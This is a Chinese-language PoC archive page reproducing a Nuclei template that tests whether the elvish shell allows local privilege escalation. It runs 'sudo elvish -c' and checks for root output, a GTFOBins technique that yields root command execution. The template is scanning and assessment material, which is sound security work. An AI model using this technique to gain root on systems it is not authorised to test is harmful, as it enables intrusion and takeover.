---
title: 'privesc-elvish: elvish - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: elvish
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-elvish.yaml
biupoc_url: https://poc.biu.life/ti/uWnBXOYAbNoxriP89F7i0SRY1UugmpsDWPnf6J9N9Re9BlB05j19zuKHwxVCuJLN0QywfND4JPYzqJ0ImdH6
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-elvish.yaml
- https://nuclei-templates.com/vulnerability/dast/
- https://gtfobins.org/gtfobins/elvish/
- https://mygit.osfipin.com/release/139076779
---

# privesc-elvish: elvish - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/uWnBXOYAbNoxriP89F7i0SRY1UugmpsDWPnf6J9N9Re9BlB05j19zuKHwxVCuJLN0QywfND4JPYzqJ0ImdH6) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：elvish
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

elvish is a Unix shell that emphasizes expressiveness and extensibility. It aims to provide a more user-friendly and programmable shell experience, with features such as a powerful scripting language, a rich set of data types, and a clean and consistent syntax.

## PoC

```yaml
id: privesc-elvish

info:
  name: elvish - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    elvish is a Unix shell that emphasizes expressiveness and extensibility. It aims to provide a more user-friendly and programmable shell experience, with features such as a powerful scripting language, a rich set of data types, and a clean and consistent syntax.
  reference:
    - https://gtfobins.github.io/gtfobins/elvish/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,elvish,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      elvish -c 'whoami'

  - engine:
      - sh
      - bash
    source: |
      sudo elvish -c 'whoami'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4a0a00473045022100b374ffd7c54c04c79d5c42eecd868d80ebb12eaf94a843f8aabf569ee1b9d10902207a107d6775214547fc236e7e0f5cd3a62c9bc5db0e4dd6611333512d3f9f7271:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-elvish-elvish-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-elvish-elvish-privilege-escalation.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-elvish.yaml
- https://nuclei-templates.com/vulnerability/dast/
- https://gtfobins.org/gtfobins/elvish/
- https://mygit.osfipin.com/release/139076779
